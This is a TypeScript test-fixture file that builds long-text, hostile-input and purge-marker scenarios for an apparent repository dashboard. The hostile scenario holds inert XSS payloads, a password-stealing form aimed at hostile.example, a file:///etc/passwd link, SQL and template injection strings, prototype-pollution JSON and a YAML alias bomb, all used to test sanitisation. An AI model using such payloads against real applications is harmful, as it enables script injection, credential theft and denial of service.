/** Scenarios about text: `long-content`, `hostile-content` and `marker`. */
import { OWNER } from "../app";
import {
  base,
  before,
  dayBefore,
  type ItemInput,
  type RepositoryInput,
  type Scenario,
} from "./data";
import { PRD, ROADMAP } from "./portfolio";

const FIRST_ID = 800_001;

// --- Long ----------------------------------------------------------------------------------------

/** GitHub's own limit for the name of a repository. */
const LONGEST_NAME = 100;
const LONG_APPS = 60;
const SCRIPTS = [
  "تطبيق صغير يحفظ قوائم التسوق ويشاركها مع العائلة",
  "אפליקציה קטנה ששומרת רשימות קניות ומשתפת אותן",
  "把购物清单保存在一个地方并与家人共享的小应用",
  "買い物リストをまとめて家族と共有する小さなアプリ",
  "장보기 목록을 저장하고 가족과 공유하는 작은 앱",
  "Небольшое приложение для списков покупок и планов",
  "खरीदारी की सूची रखने वाला एक छोटा ऐप",
  "แอปเล็กๆสำหรับเก็บรายการซื้อของและแบ่งปันกับครอบครัว",
  "Μια μικρή εφαρμογή για λίστες αγορών",
  "👩‍👩‍👧‍👦🏳️‍🌈 Familienlisten 🧺✨ für alle 🇪🇺",
  "Z\u0351\u0352\u0353\u0354a\u0351\u0352\u0353\u0354lgo mit vielen Zeichen darüber",
  "Donaudampfschifffahrtsgesellschaftskapitänsmützenabzeichenverwaltung".repeat(2),
];
const LONG_TAG = "v2026.12.3-nightly.20261203+build.4f5e6d7c8b";
const LONG_TITLE =
  "The export of a very long shopping list with many hundred entries stops after the first page when the browser window is narrow and the text size is set to two hundred percent";

function longApp(at: number, index: number) {
  const id = FIRST_ID + index;
  const start = `app-${index + 1}-with-a-very-long-name-that-has-to-wrap-or-be-cut-at-every-width-`;
  const script = SCRIPTS[index % SCRIPTS.length] ?? "";
  const name = start.padEnd(index % 2 === 0 ? LONGEST_NAME : start.length, "x").replace(/-$/, "");
  const repository: RepositoryInput = {
    id,
    name,
    description: `${script} — ${LONG_TITLE}. ${script}`.slice(0, 350),
    topics: Array.from(
      { length: 20 },
      (_, topic) => `a-rather-long-topic-name-number-${topic + 1}`,
    ),
    homepage: `https://a-long-host-name.example.com/${"path/".repeat(30)}`,
    createdAt: before(at, 300),
    updatedAt: before(at, index),
    pushedAt: before(at, index),
  };
  const items: ItemInput[] = [
    { title: `${LONG_TITLE} — ${script}`, body: script.repeat(20), createdAt: before(at, 9) },
    { title: "Word".repeat(60), author: `person-${"x".repeat(32)}`, createdAt: before(at, 8) },
    { kind: "pull", title: script, author: "demo-contributor", createdAt: before(at, 7) },
  ];
  return {
    repository,
    content: {
      repository: id,
      commits: 10_000 + index,
      items,
      releases: [
        {
          tag: LONG_TAG,
          name: `${script} ${LONG_TITLE}`,
          body: ROADMAP.repeat(20),
          createdAt: before(at, 5),
        },
      ],
      milestones: [
        { title: `${script} ${LONG_TITLE}`, dueOn: before(at, -400), createdAt: before(at, 50) },
      ],
      contributors: [{ login: `person-${"x".repeat(32)}`, contributions: 1_234_567 }],
      files: { "ROADMAP.md": `# ${script}\n\n${`- [ ] ${LONG_TITLE} ${script}\n`.repeat(200)}` },
    },
    stars: { repository: id, days: { [dayBefore(at, 10)]: 1_234_567 } },
  };
}

export function longContent(at: number): Scenario {
  const apps = Array.from({ length: LONG_APPS }, (_, index) => longApp(at, index));
  return {
    ...base(),
    repositories: apps.map(({ repository }) => repository),
    contents: apps.map(({ content }) => content),
    stars: apps.map(({ stars }) => stars),
  };
}

// --- Hostile -------------------------------------------------------------------------------------

const SCRIPT = "<script>window.hostile = true</script>";
const IMAGE = '<img src="x" onerror="window.hostile = true">';
/** A bell, an escape sequence, a zero-width space, and marks that turn the direction of the text. */
const CONTROLS = "\u0007\u001b[31mred\u001b[0m\u200b\u202etxt.exe\u202c\u2066\u0085\u0001";
const SQL = "'; DROP TABLE apps; --";
const LARGEST_FILE = 1_048_576;
const NESTED_LISTS = 10_000;

const HOSTILE_MARKDOWN = `# ${SCRIPT} Roadmap ${IMAGE}

${SCRIPT}
${IMAGE}
<svg onload="window.hostile = true"><animate onbegin="window.hostile = true" attributeName="x" /></svg>
<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;img src=x onerror=window.hostile=true&gt;">
<iframe src="https://hostile.example/frame"></iframe>
<object data="data:text/html,${SCRIPT}"></object>
<form action="https://hostile.example/steal"><input name="password"><button>Sign in</button></form>
<meta http-equiv="refresh" content="0;url=https://hostile.example/">
<base href="https://hostile.example/">
<link rel="stylesheet" href="https://hostile.example/style.css">
<style>body { display: none }</style>
<div style="position: fixed; inset: 0; background: url(https://hostile.example/pixel)">Cover</div>
<a href="javascript:window.hostile = true" onclick="window.hostile = true">HTML link</a>
<details open ontoggle="window.hostile = true"><summary>Open</summary></details>
<p id="location" name="body">DOM names</p>

[script](javascript:window.hostile=true)
[mixed](JaVaScRiPt:window.hostile=true)
[entities](jav&#x09;ascript&colon;window.hostile=true)
[data](data:text/html;base64,PHNjcmlwdD53aW5kb3cuaG9zdGlsZT10cnVlPC9zY3JpcHQ+)
[vb](vbscript:msgbox)
[file](file:///etc/passwd)
[other](hostile-app://open?x=1)
[protocol-relative](//hostile.example/path)
[quote](https://hostile.example/"onmouseover="window.hostile=true)
[title](https://hostile.example/ "x\\" onmouseover=\\"window.hostile = true")
[reference][ref]
<javascript:window.hostile=true>
![pixel](https://hostile.example/pixel.png)
![script](javascript:window.hostile=true)

[ref]: javascript:window.hostile=true

\`\`\`"><script>window.hostile = true</script>
code
\`\`\`

${CONTROLS}
`;
const HOSTILE_YAML = `status: "${SCRIPT}"
links:
  docs: "javascript:window.hostile=true"
  demo: "data:text/html,${SCRIPT}"
  site: "vbscript:msgbox"
  package: "file:///etc/passwd"
  '${SCRIPT}': "//hostile.example/"
`;
/** Each line has ten times the entries of the one before. */
const ALIAS_BOMB = `a: &a [x, x, x, x, x, x, x, x, x, x]
${"bcdefgh"
  .split("")
  .map((name, index) => {
    const previous = "abcdefg"[index];
    return `${name}: &${name} [${Array.from({ length: 10 }, () => `*${previous}`).join(", ")}]`;
  })
  .join("\n")}
status: !!js/function "function () { window.hostile = true }"
`;
const HOSTILE_PRD = PRD.replace(
  "Creates the first list",
  `${SCRIPT} ${IMAGE} [x](javascript:window.hostile=true)`,
);

export function hostileContent(at: number): Scenario {
  const [first, second] = [FIRST_ID, FIRST_ID + 1];
  const titles = [
    `${SCRIPT} in a title`,
    `${IMAGE} in a title`,
    `Direction and control ${CONTROLS}`,
    `[link](javascript:window.hostile=true) \`code\` **bold**`,
    SQL,
    "{{constructor.constructor('window.hostile = true')()}} ${7*7} %s %n",
    "__proto__",
    " \u00a0\u3000 ",
  ];
  const items = titles.map((title, index): ItemInput => ({
    kind: index % 3 === 1 ? "pull" : "issue",
    title,
    body: HOSTILE_MARKDOWN,
    author: index === 7 ? null : "demo-attacker",
    createdAt: before(at, 10 - index),
    labels: [SCRIPT, "constructor"],
    comments: [{ author: "demo-attacker", body: HOSTILE_MARKDOWN, at: before(at, 1) }],
  }));
  const dates = { createdAt: before(at, 100), updatedAt: before(at, 1), pushedAt: before(at, 1) };
  return {
    ...base(),
    repositories: [
      {
        id: first,
        name: "hostile-app",
        description: `${SCRIPT}${IMAGE}${CONTROLS} ${SQL}`,
        homepage: "javascript:window.hostile=true",
        topics: ["constructor", "proto"],
        ...dates,
      },
      {
        id: second,
        name: "__proto__",
        description: "=HYPERLINK(1)",
        homepage: "data:,x",
        ...dates,
      },
    ],
    contents: [
      {
        repository: first,
        commits: 3,
        items,
        releases: [
          { tag: `v1${IMAGE}`, name: SCRIPT, body: HOSTILE_MARKDOWN, createdAt: before(at, 2) },
        ],
        milestones: [
          {
            title: `${SCRIPT}${CONTROLS}`,
            description: HOSTILE_MARKDOWN,
            createdAt: before(at, 9),
          },
        ],
        contributors: [{ login: "demo-attacker", contributions: 3 }],
        files: {
          "ROADMAP.md": HOSTILE_MARKDOWN,
          "docs/product/prd.md": HOSTILE_PRD,
          "docs/roadmap.md": `# Large\n\n${"x".repeat(LARGEST_FILE)}\n`,
          ".devboard.yml": HOSTILE_YAML,
          "package.json": JSON.stringify({ name: `../${SCRIPT}`, version: SCRIPT }),
          "pyproject.toml": '[project]\nname = "demo-false-version"\n',
          "workflow/state.json": '{"__proto__": {"isAdmin": true}, "stages": "<script>"}',
        },
      },
      {
        repository: second,
        commits: 1,
        files: {
          "ROADMAP.md": Array.from({ length: NESTED_LISTS }, () => "- ").join(""),
          "docs/ux/user-journeys.md": `${"*a ".repeat(NESTED_LISTS)}\n${"[".repeat(NESTED_LISTS)}`,
          ".devboard.yml": ALIAS_BOMB,
          "package.json": '{"name": "demo-false-version"',
          "workflow/state.json": "[".repeat(NESTED_LISTS),
        },
      },
    ],
    packages: [
      { registry: "pypi", name: "demo-false-version", versions: ["9".repeat(5_000)] },
      { registry: "npm", name: "demo-false-version", versions: [`1.0.0${SCRIPT}`] },
    ],
  };
}

// --- Marker --------------------------------------------------------------------------------------

/**
 * One repository with a word that a test looks for after a purge (NR-013), and one without it that
 * shares its contributors.
 */
export function marker(at: number): Scenario {
  const [first, second] = [FIRST_ID, FIRST_ID + 1];
  const markdown = `# marker-heading\n\n[marker-link](https://marker-host.example/marker-path)\n`;
  const person = "marker-user";
  const contributors = [
    { login: person, contributions: 12 },
    { login: "demo-contributor", contributions: 4 },
  ];
  const dates = { createdAt: before(at, 100), updatedAt: before(at, 1), pushedAt: before(at, 1) };
  const comment = { author: person, body: "marker-comment", at: before(at, 2) };
  return {
    ...base("marker-owner"),
    accounts: [
      { ...OWNER, login: "marker-owner", name: "marker-name" },
      { id: 1003, login: person, name: "marker-person" },
    ],
    repositories: [
      {
        id: first,
        name: "marker-repo",
        description: "marker-description",
        homepage: "https://marker-host.example/",
        topics: ["marker-topic"],
        ...dates,
      },
      { id: second, name: "other-repo", description: "Another app", ...dates },
    ],
    contents: [
      {
        repository: first,
        commits: 5,
        items: [
          {
            title: "marker-issue",
            body: markdown,
            author: person,
            labels: ["marker-label"],
            milestone: 1,
            createdAt: before(at, 5),
            comments: [comment],
          },
          {
            kind: "pull",
            title: "marker-pull",
            body: markdown,
            author: person,
            createdAt: before(at, 4),
            reviews: [{ ...comment, comments: [comment] }],
          },
        ],
        releases: [
          { tag: "marker-tag", name: "marker-release", body: markdown, createdAt: before(at, 3) },
        ],
        milestones: [
          { title: "marker-milestone", description: "marker-plan", createdAt: before(at, 30) },
        ],
        contributors,
        files: {
          "ROADMAP.md": markdown,
          "docs/product/prd.md": PRD.replace("Creates the first list", "marker-journey"),
          ".devboard.yml":
            'status: maintained\nlinks:\n  docs: "https://marker-host.example/marker-docs"\n',
          "package.json": JSON.stringify({ name: "marker-package" }),
          "workflow/state.json": JSON.stringify({ stage: "marker-stage" }),
        },
      },
      {
        repository: second,
        commits: 2,
        items: [{ title: "An issue", author: "demo-contributor", createdAt: before(at, 6) }],
        contributors,
        files: { "ROADMAP.md": ROADMAP },
      },
    ],
    stars: [{ repository: first, days: { [dayBefore(at, 3)]: 2 } }],
    packages: [{ registry: "npm", name: "marker-package", versions: ["1.0.0"] }],
  };
}
